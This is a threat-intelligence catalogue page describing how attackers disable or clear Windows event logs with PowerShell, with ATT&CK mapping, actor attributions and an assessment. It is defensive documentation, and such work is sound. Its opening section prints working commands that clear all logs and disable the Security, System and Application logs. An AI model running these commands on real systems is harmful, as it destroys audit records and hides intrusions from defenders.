[Catalogue](../README.md) / [Threat vectors](README.md)

# Disable Windows event logging through PowerShell

*Threat vector · `threat::1.0` · version 2 · modified 2022-01-06 · TLP:CLEAR*

Threat actors can use PowerShell to disable Windows event logging.
They use this technique for example to disable diagnostic eventlogs
or some individual Windows log (for example: Application, Security
or System log).

Disabling of Application log can cause lost of the tracks for specific
application, for example: lack of visibility for authentication, time of
logon, failure events of the application or other related application
details.

Threat actors may disable Security Event log to prevent detection of
their logons on the system: number of logons, timestamp of the logon and 
with what privilege account and username they logon on the system. 

PowerShell command to clear event logs with 'Disable-EventLog' cmdlet:

Disable-EventLog -LogName "Parameter"
where the "Parameter" can be Application, Security or System

Example how to clear individual logs with -ListLog parameter:

(Get-WinEvent -ListLog *).LogName | %{[System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog($_)}

The threat actors can specify the logname and clear an individual log with:
[System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog("Microsoft-Windows-FailoverClustering/Diagnostic")

With the following section the Event log is disabled competely:

$wineventlog = get-winevent -ListLog "Microsoft-Windows-FailoverClustering/Diagnostic" -ComputerName hyperv-01
$wineventlog.IsEnabled = $false
$wineventlog.SaveChanges()

If the threat actors want to disable multiple event logs at once, they can
use a loop in their customly prepared PowerShell script to iterate through a
list of event log names and disable them one by one.

Example:

# Create a list of event log names to disable
$eventLogs = "Application", "System", "Security"

# Iterate through the list of event logs and disable them one by one
foreach ($eventLog in $eventLogs) {
Disable-EventLog -LogName $eventLog
}

This script will disable the "Application", "System", and "Security" event logs on the local computer.
There is an option to modify the list of event logs to include any other specific event log that the
threat actor wants to disable.

| Property | Value |
| --- | --- |
| Criticality | Medium |
| Severity | Moderate incident |
| Kill chain | Defense Evasion |
| Surface | Windows, AWS, Azure, Windows::Desktop, Log Management, Remote Access, Web Servers, Azure::Compute::Virtual Machines |
| Actors | [Enterprise] APT29, UNC2452, [Enterprise] Sandworm Team, GreyEnergy |
| ATT&CK | [`T1562.002`](https://attack.mitre.org/techniques/T1562/002) Impair Defenses: Disable Windows Event Logging |
| Detection coverage | None |

> [!WARNING]
> No detection objective addresses this threat vector yet.

**On this page:** [Assessment](#assessment) · [Surface](#surface) · [Actors](#actors) · [ATT&CK techniques](#attck-techniques) · [References](#references) · [Metadata](#metadata)

## Assessment

**Criticality: Medium**. A Medium priority incident may affect public health or safety, national security, economic security, foreign relations, civil liberties, or public confidence.

**Terrain:** A threat actor has gained control over a Windows endpoint and has
privileges to disable event logging by using PowerShell commands or
scripts.

**Kill chain** (phase 7 of 18, stage Initial Foothold): … Exploitation → Persistence → **Defense Evasion** → Command & Control → Pivoting …

```mermaid
flowchart TB
    accTitle: Kill-chain position
    accDescr: The threat's own phase, and the phases of the threats chained to it.
    subgraph lane1["Initial Foothold"]
        direction LR
        kc1(["Reconnaissance"])
        kc2(["Weaponization"])
        kc3(["Delivery"])
        kc4(["Social Engineering"])
        kc5(["Exploitation"])
        kc6(["Persistence"])
        kc7(["Defense Evasion<br>this threat"])
        kc8(["Command & Control"])
    end
    subgraph lane2["Network Propagation"]
        direction LR
        kc9(["Pivoting"])
        kc10(["Discovery"])
        kc11(["Privilege Escalation"])
        kc12(["Execution"])
        kc13(["Credential Access"])
        kc14(["Lateral Movement"])
    end
    subgraph lane3["Action on Objectives"]
        direction LR
        kc15(["Collection"])
        kc16(["Exfiltration"])
        kc17(["Impact"])
        kc18(["Objectives"])
    end
    kc1 --> kc2
    kc2 --> kc3
    kc3 --> kc4
    kc4 --> kc5
    kc5 --> kc6
    kc6 --> kc7
    kc7 --> kc8
    kc9 --> kc10
    kc10 --> kc11
    kc11 --> kc12
    kc12 --> kc13
    kc13 --> kc14
    kc15 --> kc16
    kc16 --> kc17
    kc17 --> kc18
    lane1 --> lane2 --> lane3
    classDef phase fill:#f9fafb,stroke:#d0d5dd,color:#475467
    classDef focus stroke-width:3px
    class kc1,kc2,kc3,kc4,kc5,kc6,kc7,kc8,kc9,kc10,kc11,kc12,kc13,kc14,kc15,kc16,kc17,kc18 phase
    class kc7 focus
    classDef current fill:#eff8ff,stroke:#1570ef,color:#102a56,stroke-width:3px
    class kc7 current
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane2 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane3 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* stadium = kill-chain phase; bold outline = this page. *Colours:* blue = this threat vector.

| Dimension | Assessment | Description |
| --- | --- | --- |
| Severity | Moderate incident | A cyber attack on a small organisation, or which poses a considerable risk to a medium-sized organisation, or preliminary indications of cyber activity against a large organisation or the government. |
| Impact | Impairement | Incapacitation of a particular key system that will cause disruptions in day-to-day operations, and eventually service delivery. |
| Leverage | Log tampering | Log tampering or modification |
| Viability | Likely | Probable (probably) - 55-80% |
| Kill chain | Defense Evasion | Techniques an attacker may specifically use for evading detection or avoiding other defenses. |

## Surface

| Surface | Description |
| --- | --- |
| Windows | Microsoft Windows operating systems (all versions) |
| AWS | Amazon Web Services cloud platform |
| Azure | Microsoft Azure cloud platform |
| Windows::Desktop | Microsoft Windows desktop editions |
| Log Management | Dedicated log management and log aggregation solutions |
| Remote Access | Remote access solutions (non-VPN) |
| Web Servers | HTTP servers and reverse proxies |
| Azure::Compute::Virtual Machines | Azure Virtual Machines |

## Actors

| Actor | ID | Source | Description |
| --- | --- | --- | --- |
| [[Enterprise] APT29](https://attack.mitre.org/groups/G0016)<br>*also IRON RITUAL, IRON HEMLOCK, NobleBaron, Dark Halo and 10 more* | `att&ck::G0016` | att&ck | [APT29](https://attack.mitre.org/groups/G0016) is threat group that has been attributed to Russia's Foreign Intelligence Service (SVR). |
| UNC2452 | `misp::2ee5ed7a-c4d0-40be-a837-20817474a15b` | misp | Reporting regarding activity related to the SolarWinds supply chain injection has grown quickly since initial disclosure on 13 December 2020. |
| [[Enterprise] Sandworm Team](https://attack.mitre.org/groups/G0034)<br>*also ELECTRUM, Telebots, IRON VIKING, BlackEnergy (Group) and 6 more* | `att&ck::G0034` | att&ck | [Sandworm Team](https://attack.mitre.org/groups/G0034) is a destructive threat group that has been attributed to Russia's General Staff Main Intelligence Directorate (GRU) Main Center for Special Technologies (GTsST) military unit 74455. |
| GreyEnergy | `misp::d52ca4c4-d214-11e8-8d29-c3e7cb78acce` | misp | ESET research reveals a successor to the infamous BlackEnergy APT group targeting critical infrastructure, quite possibly in preparation for damaging attacks |

## ATT&CK techniques

| Technique | Name | Tactics | Detected by | Summary |
| --- | --- | --- | --- | --- |
| [`T1562.002`](https://attack.mitre.org/techniques/T1562/002) | Impair Defenses: Disable Windows Event Logging | Defense Evasion | *No rule* | Adversaries may disable Windows event logging to limit data that can be leveraged for detections and audits. |

## References

| Kind | Key | Reference |
| --- | --- | --- |
| Public | 1 | [https://www.reddit.com/r/PowerShell/comments/5fxblg/disable_event_logs_with_powershell/](https://www.reddit.com/r/PowerShell/comments/5fxblg/disable_event_logs_with_powershell/) |
| Public | 2 | [https://www.manageengine.com/network-monitoring/Eventlog_Tutorial_Part_I.html#:\~:text=Types%20of%20Event%20Logs%20Each%20event%20entry%20is,Audit%20%28Security%20Log%29%20and%20Failure%20Audit%20%28Security%20Log%29.](https://www.manageengine.com/network-monitoring/Eventlog_Tutorial_Part_I.html#:~:text=Types%20of%20Event%20Logs%20Each%20event%20entry%20is,Audit%20%28Security%20Log%29%20and%20Failure%20Audit%20%28Security%20Log%29.) |
| Public | 3 | [https://social.technet.microsoft.com/Forums/officeocs/en-US/43753fb1-7055-4994-93ef-43ea828acc58/disable-windows-powershell-event-logging](https://social.technet.microsoft.com/Forums/officeocs/en-US/43753fb1-7055-4994-93ef-43ea828acc58/disable-windows-powershell-event-logging) |

## Metadata

| Field | Value |
| --- | --- |
| UUID | `e5e4397f-eea4-423b-8b71-9b30d34a9d59` |
| Schema | `threat::1.0` |
| Version | `2` |
| Created | `2022-01-06` |
| Modified | `2022-01-06` |
| TLP | clear (`TLP:CLEAR`) |
| Organisation | EC DIGIT CSOC (`56b0a0f0-b0bc-47d9-bb46-02f80ae2065a`) |

<!-- Generated by opentide (opentide generate docs). Edit the object's YAML instead: this page is rewritten on every run. -->
